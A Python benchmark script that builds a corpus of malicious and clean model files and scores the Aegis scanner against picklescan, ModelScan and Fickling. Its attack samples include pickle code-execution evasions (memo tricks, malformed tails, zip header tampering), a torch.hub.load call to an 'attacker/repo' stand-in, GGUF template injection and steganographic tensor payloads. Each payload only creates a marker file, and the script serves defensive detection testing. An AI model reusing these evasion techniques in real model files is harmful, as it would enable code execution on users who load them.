"""Detection comparison: Aegis against picklescan, ModelScan and Fickling on the same files.

The corpus is the benign attack samples from Aegis's own test suite (each payload would only
create a marker file, and no tool here runs it), plus clean files to count false alarms. Every
sample is labelled with the technique it uses. All four tools are static scanners.

Usage:
    python benchmarks/comparison.py --tools-python /path/to/python   # a Python with picklescan, modelscan, fickling
    python benchmarks/comparison.py --report-only

Results: benchmarks/results/comparison.json; report: docs/comparison.md.
"""

from __future__ import annotations

import argparse
import io
import json
import os
import pickle
import struct
import subprocess
import sys
import tarfile
import tempfile
import zipfile
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

RESULTS_PATH = ROOT / "benchmarks" / "results" / "comparison.json"
REPORT_PATH = ROOT / "docs" / "comparison.md"
TOOLS = ("aegis", "picklescan", "modelscan", "fickling")
# The model formats each tool says it checks. A tool is scored only on files in its formats; on
# other files its result is recorded but counts as "not applicable", neither a miss nor a hit.
SUPPORTED = {
    "aegis": {"pickle", "keras", "gguf", "safetensors"},
    "picklescan": {"pickle"},
    "modelscan": {"pickle", "keras"},
    "fickling": {"pickle"},
}
CATEGORIES = {
    "pickle": "Code execution in pickle-based checkpoints",
    "format": "Code execution in other formats (GGUF chat templates, Keras)",
    "tensor": "Payloads hidden in safetensors tensors and metadata",
    "clean": "Clean files (any flag is a false alarm)",
}


@dataclass(frozen=True)
class Sample:
    id: str
    category: str
    technique: str
    file: str
    format: str  # pickle (raw, zip, tar, 7z, numpy), keras, gguf or safetensors
    build: Callable[[Path, Path], bytes]  # (corpus dir, marker path) -> file bytes

    @property
    def malicious(self) -> bool:
        return self.category != "clean"


class _Exec:
    """Pickles as os.system("touch <marker>"). Never unpickled by any tool here."""

    def __init__(self, marker: Path):
        self.marker = marker

    def __reduce__(self):
        return (os.system, (f"touch {self.marker}",))


def _t():
    """The fixture helpers of the test suite: the same bytes the tests check Aegis against."""
    from tests import test_pickle_bypasses as t

    return t


def _zip(entries: dict[str, bytes], compression: int = zipfile.ZIP_STORED) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression=compression) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def _tar(members: list[tuple[str, bytes]]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        for name, data in members:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def _torch_zip(payload: bytes) -> bytes:
    return _zip({"archive/data.pkl": payload, "archive/version": b"3\n", "archive/byteorder": b"little"})


def _patched_zip(marker: Path, signature: bytes, offset: int, fmt: str, transform) -> bytes:
    t = _t()
    return t._patch_all(_torch_zip(pickle.dumps(_Exec(marker), protocol=2)), signature, offset, fmt, transform)


def _no_central_directory(marker: Path) -> bytes:
    blob = _torch_zip(pickle.dumps(_Exec(marker), protocol=2))
    cut = blob.rfind(b"PK\x05\x06")
    return blob[:cut] + b"\x00" * (len(blob) - cut)


def _seven_zip(marker: Path) -> bytes:
    import py7zr

    buffer = io.BytesIO()
    with py7zr.SevenZipFile(buffer, "w") as archive:
        archive.writestr(pickle.dumps(_Exec(marker), protocol=2), "archive/data.pkl")
    return buffer.getvalue()


def _npy_object(marker: Path) -> bytes:
    import numpy as np

    buffer = io.BytesIO()
    np.save(buffer, np.array([_Exec(marker)], dtype=object), allow_pickle=True)
    return buffer.getvalue()


def _legacy_torch(payload: bytes) -> bytes:
    return (
        pickle.dumps(0x1950A86A20F9469CFC6C, protocol=2)
        + pickle.dumps(1001, protocol=2)
        + pickle.dumps({}, protocol=2)
        + payload
        + pickle.dumps([], protocol=2)
    )


def _gguf(template: str) -> bytes:
    import numpy as np

    from tests.test_model_formats import gguf_bytes

    weights = np.random.default_rng(0).normal(0, 0.02, 1 << 16).astype(np.float32).tobytes()
    return gguf_bytes(
        [("general.alignment", 32), ("tokenizer.chat_template", template)],
        [("blk.0.attn_q.weight", [1 << 16], 0, weights)],
    )


def _keras(layers: list[dict]) -> bytes:
    config = {"class_name": "Sequential", "config": {"name": "seq", "layers": layers}}
    return _zip({"config.json": json.dumps(config).encode(), "metadata.json": b'{"keras_version": "3.5.0"}'})


def _safetensors(tensors: dict, metadata: dict | None = None) -> bytes:
    from safetensors.numpy import save

    return save(tensors, metadata=metadata)


def _weights(seed: int = 0):
    import numpy as np

    return np.random.default_rng(seed).normal(0, 0.02, (256, 256)).astype(np.float32)


def _overwritten():
    import numpy as np

    blob = np.random.default_rng(3).integers(0, 256, 256 * 256 * 4, dtype=np.uint8).view(np.float32)
    return {"a.weight": _weights(1), "b.weight": blob.reshape(256, 256)}


def _lsb_text():
    import numpy as np

    weights = _weights(2)
    bits = np.unpackbits(np.frombuffer(b"connect 10.0.0.5:4444 and run the payload " * 1600, dtype=np.uint8))
    raw = weights.view(np.uint32).copy().reshape(-1)
    raw = (raw & ~np.uint32(1)) | bits[: raw.size].astype(np.uint32)
    return {"a.weight": _weights(1), "b.weight": raw.view(np.float32).reshape(256, 256)}


def _clean_torch() -> bytes:
    import torch

    buffer = io.BytesIO()
    torch.save(torch.nn.Linear(16, 4).state_dict(), buffer)
    return buffer.getvalue()


def _clean_legacy_torch() -> bytes:
    import torch

    buffer = io.BytesIO()
    torch.save({"w": torch.ones(8, 8)}, buffer, _use_new_zipfile_serialization=False)
    return buffer.getvalue()


def _clean_npz() -> bytes:
    import numpy as np

    buffer = io.BytesIO()
    np.savez(buffer, a=np.ones(4), b=np.zeros((2, 2)))
    return buffer.getvalue()


def corpus() -> list[Sample]:
    t = _t()
    plain = lambda m: pickle.dumps(_Exec(m), protocol=2)  # noqa: E731
    keras_mod = __import__("tests.test_model_formats", fromlist=["DENSE"])
    template_mod = __import__("tests.test_template_scan", fromlist=["BYPASSES"])
    obfuscated = template_mod.BYPASSES["concatenated_name"].replace("{{ cycler.__init__ if false }}", "")
    p = "pickle"
    return [
        Sample(
            "os-system-pickle", p, "Plain `os.system` pickle (baseline)", "plain.pkl", "pickle", lambda d, m: plain(m)
        ),
        Sample(
            "builtins-eval", p, "`builtins.eval` global (baseline)", "eval.pkl", "pickle", lambda d, m: t.eval_global()
        ),
        Sample(
            "torch-zip",
            p,
            "PyTorch zip checkpoint with an `os.system` data.pkl (baseline)",
            "model.pt",
            "pickle",
            lambda d, m: _torch_zip(plain(m)),
        ),
        Sample(
            "protocol-0",
            p,
            "Protocol 0 (text) pickle",
            "p0.pkl",
            "pickle",
            lambda d, m: pickle.dumps(_Exec(m), protocol=0),
        ),
        Sample(
            "memo-stack-global",
            p,
            "Callable assembled from memoized strings, with decoy strings (STACK_GLOBAL)",
            "memo.pkl",
            "pickle",
            lambda d, m: t.memo_assembled_system(m),
        ),
        Sample(
            "long-memo-opcodes",
            p,
            "`subprocess.check_call` through PUT/GET and LONG_BINPUT/LONG_BINGET",
            "longmemo.pkl",
            "pickle",
            lambda d, m: (
                b"\x80\x04"
                + t._u("subprocess")
                + b"p7\n"
                + t._u("check_call")
                + b"r\x00\x01\x00\x00"
                + b"00"
                + b"g7\n"
                + b"j\x00\x01\x00\x00"
                + b"\x93"
                + b"N."
            ),
        ),
        Sample(
            "renamed-extension",
            p,
            "Pickle saved with a `.safetensors` name",
            "model.safetensors",
            "pickle",
            lambda d, m: plain(m),
        ),
        Sample(
            "7z-wrapped",
            p,
            "Checkpoint repackaged as 7z (nullifAI)",
            "model.7z.pt",
            "pickle",
            lambda d, m: _seven_zip(m),
        ),
        Sample(
            "npy-object",
            p,
            "Object-dtype numpy array carrying a pickle",
            "weights.npy",
            "pickle",
            lambda d, m: _npy_object(m),
        ),
        Sample(
            "junk-prefix",
            p,
            "Payload after a junk prefix (not a valid pickle start)",
            "model.bin",
            "pickle",
            lambda d, m: b"\x00\x00\x00" + t.eval_global(),
        ),
        Sample(
            "broken-tail",
            p,
            "Payload before a malformed tail (nullifAI broken pickle)",
            "broken.pkl",
            "pickle",
            lambda d, m: plain(m)[:-1] + b"\xff\xfe broken tail",
        ),
        Sample(
            "after-malformed",
            p,
            "Payload only after a malformed region",
            "after.pkl",
            "pickle",
            lambda d, m: pickle.dumps({"w": 1}, protocol=2)[:-1] + b"\xff\xfe\xfd" + t.eval_global(),
        ),
        Sample(
            "legacy-torch",
            p,
            "Legacy (pre-zip) torch.save file, payload in the object pickle",
            "legacy.pt",
            "pickle",
            lambda d, m: _legacy_torch(plain(m)),
        ),
        Sample(
            "legacy-tar-pickle",
            p,
            "Legacy tar checkpoint, payload in the `pickle` member",
            "legacy_tar.pt",
            "pickle",
            lambda d, m: _tar([("sys_info", pickle.dumps({})), ("pickle", plain(m))]),
        ),
        Sample(
            "legacy-tar-storages",
            p,
            "Legacy tar checkpoint, payload in a later `storages` descriptor",
            "legacy_storages.tar",
            "pickle",
            lambda d, m: _tar(
                [
                    ("sys_info", pickle.dumps({})),
                    ("storages", t._storages_member([b"\x00" * 256, b"\x00" * 256], descriptor_payload=plain(m))),
                ]
            ),
        ),
        Sample(
            "legacy-tar-tensors",
            p,
            "Legacy tar checkpoint, payload in a later `tensors` record",
            "legacy_tensors.tar",
            "pickle",
            lambda d, m: _tar([("sys_info", pickle.dumps({})), ("tensors", t._tensors_member(3, t.eval_global()))]),
        ),
        Sample(
            "zip-encryption-flag",
            p,
            "Zip entry with the encryption flag set (PyTorch ignores it)",
            "flagged.pt",
            "pickle",
            lambda d, m: t._patch_all(
                t._patch_all(_torch_zip(plain(m)), b"PK\x03\x04", 6, "<H", lambda v: v | 1),
                b"PK\x01\x02",
                8,
                "<H",
                lambda v: v | 1,
            ),
        ),
        Sample(
            "zip-bad-crc",
            p,
            "Zip entry with a wrong CRC",
            "crc.pt",
            "pickle",
            lambda d, m: t._patch_all(
                t._patch_all(_torch_zip(plain(m)), b"PK\x01\x02", 16, "<I", lambda v: v ^ 0xDEADBEEF),
                b"PK\x03\x04",
                14,
                "<I",
                lambda v: v ^ 0xDEADBEEF,
            ),
        ),
        Sample(
            "zip-no-central-directory",
            p,
            "Zip with a destroyed central directory",
            "nocd.pt",
            "pickle",
            lambda d, m: _no_central_directory(m),
        ),
        Sample(
            "runtime-callable",
            p,
            "Calling the result of a call (`operator.attrgetter` chain)",
            "chain.pkl",
            "pickle",
            lambda d, m: t._ATTRGETTER_RESULT + f"(S'touch {m}'\ntR.".encode(),
        ),
        Sample(
            "runtime-callable-memo",
            p,
            "Runtime-built callable stored in the memo, then called",
            "chain_memo.pkl",
            "pickle",
            lambda d, m: t._ATTRGETTER_RESULT + b"p0\n0g0\n" + f"(S'touch {m}'\ntR.".encode(),
        ),
        Sample(
            "embedded-storage-pickle",
            p,
            "Payload inside a pickle embedded in a torch storage (`_load_from_bytes`)",
            "embedded.pkl",
            "pickle",
            lambda d, m: (
                b"\x80\x03ctorch.storage\n_load_from_bytes\nB"
                + struct.pack("<I", len(t.eval_global()))
                + t.eval_global()
                + b"\x85R."
            ),
        ),
        Sample(
            "torch-hub-load",
            p,
            "`torch.hub.load` (fetches and runs remote code)",
            "hub.pkl",
            "pickle",
            lambda d, m: b"\x80\x02ctorch.hub\nload\n" + t._u("attacker/repo") + b"\x85R.",
        ),
        Sample(
            "gguf-template-injection",
            "format",
            "Jinja template injection in a GGUF chat template (CVE-2024-34359)",
            "evil.gguf",
            "gguf",
            lambda d, m: _gguf(keras_mod.SSTI_TEMPLATE),
        ),
        Sample(
            "gguf-template-obfuscated",
            "format",
            "GGUF template injection with the name built at render time",
            "obfuscated.gguf",
            "gguf",
            lambda d, m: _gguf(obfuscated),
        ),
        Sample(
            "keras-lambda",
            "format",
            "Keras `Lambda` layer carrying Python bytecode",
            "lambda.keras",
            "keras",
            lambda d, m: _keras([keras_mod.DENSE, keras_mod.LAMBDA]),
        ),
        Sample(
            "keras-custom-object",
            "format",
            "Keras custom object from a third-party module",
            "custom.keras",
            "keras",
            lambda d, m: _keras([keras_mod.DENSE, keras_mod.CUSTOM]),
        ),
        Sample(
            "safetensors-overwritten",
            "tensor",
            "Tensor overwritten with random (encrypted) bytes",
            "overwritten.safetensors",
            "safetensors",
            lambda d, m: _safetensors(_overwritten()),
        ),
        Sample(
            "safetensors-lsb-text",
            "tensor",
            "Text hidden in the lowest mantissa bit of every weight",
            "lsb.safetensors",
            "safetensors",
            lambda d, m: _safetensors(_lsb_text()),
        ),
        Sample(
            "safetensors-metadata",
            "tensor",
            "Payload in safetensors `__metadata__`",
            "meta.safetensors",
            "safetensors",
            lambda d, m: _safetensors({"a.weight": _weights(1)}, {"note": "aGVsbG8g" * 4096}),
        ),
        Sample(
            "clean-pickle",
            "clean",
            "Plain pickle of a dict of lists",
            "clean.pkl",
            "pickle",
            lambda d, m: pickle.dumps({"weights": [0.1, 0.2], "step": 3}, protocol=2),
        ),
        Sample(
            "clean-torch", "clean", "PyTorch `torch.save` state dict", "clean.pt", "pickle", lambda d, m: _clean_torch()
        ),
        Sample(
            "clean-legacy-torch",
            "clean",
            "Legacy (pre-zip) `torch.save` file",
            "clean_legacy.pt",
            "pickle",
            lambda d, m: _clean_legacy_torch(),
        ),
        Sample("clean-npz", "clean", "numpy `.npz` archive", "clean.npz", "pickle", lambda d, m: _clean_npz()),
        Sample(
            "clean-safetensors",
            "clean",
            "safetensors with normal weights",
            "clean.safetensors",
            "safetensors",
            lambda d, m: _safetensors({"a.weight": _weights(1), "b.weight": _weights(2)}),
        ),
        Sample(
            "clean-gguf",
            "clean",
            "GGUF with a plain chat template",
            "clean.gguf",
            "gguf",
            lambda d, m: _gguf(keras_mod.CLEAN_TEMPLATE),
        ),
        Sample(
            "clean-keras",
            "clean",
            "Keras model with a Dense layer",
            "clean.keras",
            "keras",
            lambda d, m: _keras([keras_mod.DENSE]),
        ),
    ]


def build(directory: Path) -> tuple[list[Sample], Path]:
    marker = directory / "MARKER"
    samples = corpus()
    for sample in samples:
        (directory / sample.file).write_bytes(sample.build(directory, marker))
    return samples, marker


def run_aegis(path: Path) -> dict:
    """`aegis scan --format json --engines none`, in process."""
    from typer.testing import CliRunner

    from aegis.cli import app

    done = CliRunner().invoke(app, ["scan", str(path), "--format", "json", "--engines", "none"])
    try:
        entry = json.loads(done.stdout)["files"][0]
    except (ValueError, KeyError, IndexError):
        return {"flagged": False, "error": f"exit {done.exit_code}"}
    findings = entry.get("findings") or []
    return {
        "flagged": bool(findings),
        "critical": any(f.get("severity") == "critical" for f in findings),
        "error": None,
    }


def _merge(runs: list[dict]) -> dict:
    """A tool's best result over several Pythons: flagged in any of them counts. ModelScan needs
    this, because its Keras check needs TensorFlow (numpy 2) and its .npy reader needs numpy 1."""
    merged = {"versions": {}, "python": runs[0]["python"], "files": {}, "configurations": len(runs)}
    for run in runs:
        for tool, ver in run["versions"].items():
            merged["versions"].setdefault(tool, ver)
        for sample_id, tools in run["files"].items():
            row = merged["files"].setdefault(sample_id, {})
            for tool, result in tools.items():
                best = row.get(tool)
                if best is None or _better(result, best):
                    row[tool] = result
    return merged


def _better(result: dict, best: dict) -> bool:
    """Flagged beats not flagged; among equals, a run that read the file beats one that errored."""
    if result["flagged"] != best["flagged"]:
        return result["flagged"]
    return bool(best.get("error")) and not result.get("error")


def run(tools_pythons: list[str]) -> dict:
    with tempfile.TemporaryDirectory() as tmp:
        directory = Path(tmp)
        samples, marker = build(directory)
        manifest = directory / "manifest.json"
        manifest.write_text(json.dumps([{"id": s.id, "file": s.file} for s in samples]))
        aegis = {s.id: run_aegis(directory / s.file) for s in samples}
        runs = []
        for index, python in enumerate(tools_pythons):
            output = directory / f"tools-{index}.json"
            subprocess.run(  # noqa: S603 - fixed argv
                [python, str(ROOT / "benchmarks" / "comparison_tools.py"), str(directory), str(manifest), str(output)],
                capture_output=True,
                check=True,
                env={**os.environ, "TF_CPP_MIN_LOG_LEVEL": "3"},
            )
            runs.append(json.loads(output.read_text()))
        others = _merge(runs)
        if marker.exists():
            raise RuntimeError("a payload executed during the comparison")
    from importlib.metadata import version

    return {
        "versions": {"aegis": version("aegis-tensor"), **others["versions"]},
        "tools_python": others["python"],
        "samples": [
            {
                "id": s.id,
                "category": s.category,
                "technique": s.technique,
                "file": s.file,
                "format": s.format,
                "results": {"aegis": aegis[s.id], **others["files"][s.id]},
            }
            for s in samples
        ],
    }


def applicable(sample: dict, tool: str) -> bool:
    return sample["format"] in SUPPORTED[tool]


def summary(results: dict) -> dict:
    """Per tool and category: flagged out of the files in formats the tool supports."""
    out: dict = {}
    for tool in TOOLS:
        out[tool] = {}
        for category in CATEGORIES:
            rows = [s for s in results["samples"] if s["category"] == category and applicable(s, tool)]
            out[tool][category] = {
                "flagged": sum(s["results"][tool]["flagged"] for s in rows),
                "total": len(rows),
                "errors": sum(
                    bool(s["results"][tool].get("error")) and not s["results"][tool]["flagged"] for s in rows
                ),
            }
        malicious = [s for s in results["samples"] if s["category"] != "clean" and applicable(s, tool)]
        out[tool]["all_malicious"] = {
            "flagged": sum(s["results"][tool]["flagged"] for s in malicious),
            "total": len(malicious),
        }
    return out


def write_report(results: dict) -> None:
    totals = summary(results)
    names = {"aegis": "Aegis", "picklescan": "picklescan", "modelscan": "ModelScan", "fickling": "Fickling"}
    v = results["versions"]
    lines = [
        "# Detection Comparison",
        "",
        "Generated by `benchmarks/comparison.py` from `benchmarks/results/comparison.json`. Aegis, "
        f"picklescan {v['picklescan']}, ModelScan {v['modelscan']} and Fickling {v['fickling']} "
        f"(Python {results['tools_python']}) checked the same files. Aegis ran with `--engines none`, so "
        "its result is its own.",
        "",
        "The malicious files are the benign attack samples of Aegis's test suite: each payload would only "
        "create a marker file, and no tool runs it (the benchmark checks that the marker never appears). "
        "A file counts as flagged when the tool reports at least one issue. A tool that cannot read a file "
        "and reports nothing has missed it.",
        "",
        "## Summary",
        "",
        "| | " + " | ".join(names[t] for t in TOOLS) + " |",
        "|---|" + "---|" * len(TOOLS),
    ]

    def total(cell: dict) -> str:
        return f"{cell['flagged']} / {cell['total']}" if cell["total"] else "—"

    for category, label in CATEGORIES.items():
        lines.append(f"| {label} | " + " | ".join(total(totals[t][category]) for t in TOOLS) + " |")
    lines.append(
        "| **All malicious files the tool supports** | "
        + " | ".join(f"**{total(totals[t]['all_malicious'])}**" for t in TOOLS)
        + " |"
    )
    lines += [
        "",
        "Each tool is scored only on the formats it says it checks: picklescan and Fickling on pickles "
        "(raw, PyTorch zip and legacy, numpy, 7z), ModelScan on pickles and Keras, Aegis on all of "
        'them plus GGUF and safetensors. "—" means the tool does not support any file in that row. '
        "The pickle row is the like-for-like comparison of all four.",
        "",
        "Each tool ran with the optional extras that widen what it checks: `picklescan[7z]`, "
        "`modelscan[tensorflow]` (for Keras) and `fickling[torch]` (for PyTorch zip checkpoints). "
        "ModelScan's Keras check needs TensorFlow, which needs numpy 2, while its `.npy` reader works only "
        "with numpy 1, so ModelScan ran in both environments and a file counts as flagged if either run "
        "flagged it. Fickling ran through `is_likely_safe` (what `fickling --check-safety` uses) on pickles "
        "and through its PyTorch wrapper on zip checkpoints, with the same threshold.",
        "",
        "## Every file",
        "",
        "✅ flagged · ❌ not flagged · ⚠️ not flagged because the tool could not read the file · "
        "— format not supported by the tool",
        "",
        "| Technique | File | " + " | ".join(names[t] for t in TOOLS) + " |",
        "|---|---|" + "---|" * len(TOOLS),
    ]

    def cell(sample: dict, tool: str) -> str:
        result = sample["results"][tool]
        if not applicable(sample, tool):
            return "—"
        if result["flagged"]:
            return "✅"
        return "⚠️" if result.get("error") else "❌"

    for category, label in CATEGORIES.items():
        lines.append(f"| **{label}** | | " + " | ".join("" for _ in TOOLS) + " |")
        for s in (s for s in results["samples"] if s["category"] == category):
            lines.append(f"| {s['technique']} | `{s['file']}` | " + " | ".join(cell(s, t) for t in TOOLS) + " |")
    lines += [
        "",
        "## Caveats",
        "",
        "- The attack samples come from Aegis's own test suite, written to cover the evasions Aegis "
        "handles. Other tools may catch techniques this corpus does not include. "
        "[public_corpus.md](public_corpus.md) runs the same four tools on public samples the Aegis team "
        "did not write.",
        "- Flagged means at least one reported issue, at any severity; it does not compare how each tool "
        "ranks or explains the finding.",
        "- Tool versions are pinned above. Newer versions may behave differently; re-run the benchmark.",
    ]
    REPORT_PATH.write_text("\n".join(lines) + "\n")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument(
        "--tools-python",
        action="append",
        help="a Python with picklescan, modelscan and/or fickling; repeat it to give a tool its best "
        "result over several environments",
    )
    parser.add_argument("--report-only", action="store_true")
    args = parser.parse_args()
    if args.report_only:
        write_report(json.loads(RESULTS_PATH.read_text()))
        return 0
    if not args.tools_python:
        parser.error("--tools-python is required")
    results = run(args.tools_python)
    RESULTS_PATH.write_text(json.dumps(results, indent=2) + "\n")
    write_report(results)
    for tool, row in summary(results).items():
        print(
            f"{tool:>10}: {row['all_malicious']['flagged']}/{row['all_malicious']['total']} supported malicious, "
            f"{row['clean']['flagged']}/{row['clean']['total']} clean flagged"
        )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
